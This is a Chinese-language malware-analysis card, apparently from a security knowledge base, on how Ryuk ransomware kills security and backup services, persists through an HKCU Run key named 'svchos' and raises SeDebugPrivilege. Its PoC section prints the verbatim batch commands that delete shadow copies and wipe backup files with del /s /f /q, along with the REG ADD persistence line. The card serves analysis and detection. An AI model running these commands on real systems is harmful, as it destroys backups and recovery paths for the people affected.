---
id: code-analysis-reverse-windows-ryuk-taskkill-vssadmin-batch-hkcu-run-svchos
title: Ryuk 勒索对抗清扫与驻留：taskkill 40+ 进程/180 服务黑名单（杀软/数据库/备份/办公）、HKCU Run 键 svchos 自启、SeDebugPrivilege 提权，加密后执行 vssadmin Delete Shadows/resize + del 备份扩展名批处理
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: ryuk-taskkill-blacklist-hkcu-run-vssadmin-shadow-delete-batch
tags:
- windows
- ransomware
- malware-analysis
- anti-forensics
- shadow-copy
- vssadmin
- process-termination
- persistence
- registry-run
- sedebugprivilege
- ryuk
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1441
  verified_at: '2026-12-20T21:44:07+08:00'
  notes: 已对照原文全文与图 06/07/11/13 核对：taskkill 40+ 进程与 180 服务（图6 片段：Acronis/Sophos 各服务、SQLsafe、Symantec System Recovery、Veeam、BackupExec 系列及进程名）、HKCU Run 键 svchos（REG ADD 命令）、SeDebugPrivilege + ProcessInfo 数组、shadow_copy_command 批处理（图13：vssadmin Delete Shadows /all /quiet、c–h 六盘 resize shadowstorage 401MB/unbounded、del /s /f /q *.VHD/*.bac/*.bak/*.wbat/*.bkf/Backup*.*/backup*.*/*.set/*.win/*.dsk）均与原文一致；原文称 >40 进程/180 服务，截图仅片段，卡内已注明。匿名化：原文作者/机构名、勒索信真实邮箱与钱包地址均未入卡。未验证点：未运行样本；图13中无 wbadmin/bcdedit，卡内未写。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-ryuk-taskkill-vssadmin-batch-hkcu-run-svchos/
draft: false
kb_aliases:
- Ryuk taskkill 黑名单
- Ryuk 服务进程终止列表
- svchos Run 键驻留
- vssadmin Delete Shadows 批处理
- vssadmin resize shadowstorage 401MB
- del 备份扩展名 VHD bac bak wbat bkf
- window.bat 白名单目录
- 勒索软件对抗清理
---

## 一句话结论

Ryuk 等加密载荷启动后先 taskkill 掉 40 多个进程与 180 个服务（杀软、数据库、备份与文档/办公类，含 Acronis、Sophos、SQLsafe、Symantec、Veeam、BackupExec 等），用 `HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 下的 `svchos` 值实现重启驻留，并提升 SeDebugPrivilege 以便全进程枚举/注入；加密前后执行批处理：`vssadmin Delete Shadows /all /quiet`、对 c–h 各盘 `vssadmin resize shadowstorage ... /maxsize=401MB|unbounded`，再用 `del /s /f /q` 删除 `*.VHD/*.bac/*.bak/*.wbat/*.bkf/Backup*.*/*.set/*.win/*.dsk` 等备份文件，彻底切断卷影/备份恢复路径。

## 原理

- **进程/服务黑名单（taskkill）**：载荷休眠数秒后先处理一个参数（若存在则把参数当路径 `DeleteFileW` 删除——用于清掉 Dropper 文件），随后用 taskkill 批量终止预先列好的超过 40 个进程与 180 个服务。原文截图可见列表片段：
  - 服务名：`Acronis VSS Provider`、`Enterprise Client service`、`Sophos Agent`/`Sophos AutoUpdate Service`/`Sophos Clean Service`/`Sophos Device Control Service`/`Sophos File Scanner Service`/`Sophos Health Service`/`Sophos MCS Agent`/`Sophos MCS Client`/`Sophos Message Router`/`Sophos Safestore Service`/`Sophos System Protection Service`/`Sophos Web Control Service`、`SQLsafe Backup Service`/`SQLsafe Filter Service`、`Symantec System Recovery`、`Veeam Backup Catalog Data Service` 等；
  - 进程名：`AcronisAgent`、`AcrSch2Svc`、`Antivirus`、`ARSM`、`BackupExecAgentAccelerator`/`BackupExecAgentBrowser`/`BackupExecDeviceMediaService`/`BackupExecJobEngine`/`BackupExecManagementService`/`BackupExecRPCService`/`BackupExecVSSProvider`、`bedbg`、`DCAgent`、`EPSecurityService`、`EPUpdateService`、`EraserSvc11710` 等。
  - 目的：停掉安全软件、数据库、备份软件（阻断其接管/恢复文件）和文档编辑器（防文件被占用无法加密）。
- **驻留**：用命令行把自己写入当前用户的 Run 键（无需管理员）：
  `REG ADD "HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "svchos" /t REG_SZ /d <载荷路径>`，使系统重启后自动执行。
- **SeDebugPrivilege**：提升到 `SeDebugPrivilege` 后，`OpenProcess(PROCESS_ALL_ACCESS)` 才能打开高权限/受保护进程，为后续向所有进程注入代码做准备。进程枚举用定长结构数组（`ProcessInfo`：`ProcessName` wchar[260] + `PID` + `ProcessOwnerAccountType`），逐条遍历注入（注入手法见 [[code-analysis-reverse-windows-ryuk-self-image-remote-thread-injection-fixed-base]]）。
- **卷影/备份清除批处理**（原文截图字符串 `shadow_copy_command`）：
  - 先 `vssadmin Delete Shadows /all /quiet`；
  - 对 c、d、e、f、g、h 六个盘符各执行两行 `vssadmin resize shadowstorage /for=<盘>: /on=<盘>: /maxsize=401MB` 与 `/maxsize=unbounded`（把卷影存储配额压到 401MB 再放开，破坏既有卷影空间）；
  - 再 `vssadmin Delete Shadows /all /quiet`；
  - 对 c–h 各盘执行 `del /s /f /q <盘>:\*.VHD <盘>:\*.bac <盘>:\*.bak <盘>:\*.wbat <盘>:\*.bkf <盘>:\Backup*.* <盘>:\backup*.* <盘>:\*.set <盘>:\*.win <盘>:\*.dsk`，删除常见备份/镜像扩展名文件与 Backup 目录内容。
- **为什么这样设计**：杀备份服务 + 删卷影 + 删备份文件三层叠加，让受害者既无法用 Windows 自带 VSS 回滚，也无法用第三方备份恢复；原文另提到白名单目录（Windows/Mozilla/Chrome/RecycleBin/Ahnlab）与 window.bat 写入位置在 Ryuk 与 HERMES 中完全一致（见关联卡）。

## 触发条件

- 勒索样本获得用户态执行权限（HKCU Run 键不需管理员；写入 Windows 目录、SeDebugPrivilege 需要管理员权限）。
- 目标系统存在卷影服务/备份文件，相关 `vssadmin`、`del` 命令可执行（未受受限令牌/AppLocker 等限制）。
- 分析前提：拿到样本与 IDA 反编译视图（截图来自 Ryuk 32 位样本）。

## 利用步骤

1. 动态（隔离环境）运行或静态看字符串：先见 `taskkill` 长列表（大量 `stop "<服务>" /y` 与 `stop <进程> /y`），确认杀软/备份软件被终止。
2. 检查注册表：`HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run` 下出现 `svchos` → 自启驻留。
3. 观察提权：`SeDebugPrivilege` + `OpenProcess(0x1FFFFF, 0, pid)` 遍历进程数组（`ProcessName[260]`、`PID`、`ProcessOwnerAccountType`）。
4. 观察加密完成后写入并执行的 `.bat`（批处理内容即上文 vssadmin/del 列表），或直接看样本内 `strcpy(shadow_copy_command, ...)` 字符串常量。
5. 防御验证：确认系统还原点/卷影副本已被删除、备份目录被清空；检查白名单目录（Chrome/Mozilla 等）是否被跳过。
6. 分析告警：结合父进程（`cmd.exe` / `wscript`）与命令行关键字 `vssadmin Delete Shadows`、`resize shadowstorage`、`del /s /f /q *.VHD` 做检测。

## PoC

原文截图中的批处理字符串（节选整理，c–h 六盘同构）：

```text
vssadmin Delete Shadows /all /quiet
vssadmin resize shadowstorage /for=c: /on=c: /maxsize=401MB
vssadmin resize shadowstorage /for=c: /on=c: /maxsize=unbounded
vssadmin resize shadowstorage /for=d: /on=d: /maxsize=401MB
vssadmin resize shadowstorage /for=d: /on=d: /maxsize=unbounded
...（e/f/g/h 盘同构）
vssadmin Delete Shadows /all /quiet
del /s /f /q c:\*.VHD c:\*.bac c:\*.bak c:\*.wbat c:\*.bkf c:\Backup*.* c:\backup*.* c:\*.set c:\*.win c:\*.dsk
del /s /f /q d:\*.VHD d:\*.bac d:\*.bak d:\*.wbat d:\*.bkf d:\Backup*.* d:\backup*.* d:\*.set d:\*.win d:\*.dsk
...（e/f/g/h 盘同构）
```

驻留命令（原文）：

```text
REG ADD "HKEY_CURRENT_USER\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /v "svchos" /t REG_SZ /d "<payload path>"
```

## 变体与关联

- 同族卡：[[code-analysis-reverse-windows-gandcrab43-kill-list-mutex-wmic-shadow-avdriver-ioctl]]（39 项黑名单 TerminateProcess + wmic 删卷影，机制不同：进程黑名单比对 vs taskkill 列表）、[[code-analysis-reverse-windows-snake4444-ransomware-string-decrypt-bat-antiforensics]]（临时 BAT 删卷影/清 RDP 与日志、自删）。
- 本文其余场景：[[code-analysis-reverse-windows-ryuk-three-tier-embedded-victim-rsa-key-aes]]、[[code-analysis-reverse-windows-ryuk-self-image-remote-thread-injection-fixed-base]]、[[code-analysis-reverse-windows-ryuk-hermes-same-source-callflow-marker-batch-attribution]]。
- 边界：本文截图仅展示部分服务/进程列表；全文声称 >40 进程与 180 服务。

## 检测与防御

- **检测**：监控 `vssadmin.exe`/`del` 的异常调用（尤其命令行含 `Delete Shadows`、`resize shadowstorage`、`\*.VHD`）；EDR 对同一进程批量终止大量服务/进程、写 HKCU Run 键 `svchos`、请求 SeDebugPrivilege 的告警；Sysmon 记录 `reg add ...\CurrentVersion\Run`。
- **防御**：HKCU Run 键防篡改；限制 `vssadmin` 等工具的执行（受控文件夹/Application Control）；备份系统放到隔离网络并禁止终端访问；关闭/保护卷影副本；最小权限运行，限制管理员令牌的使用。
- **响应**：发现 `svchos` Run 值即清除；检查卷影与备份是否被删，恢复前先隔离主机。
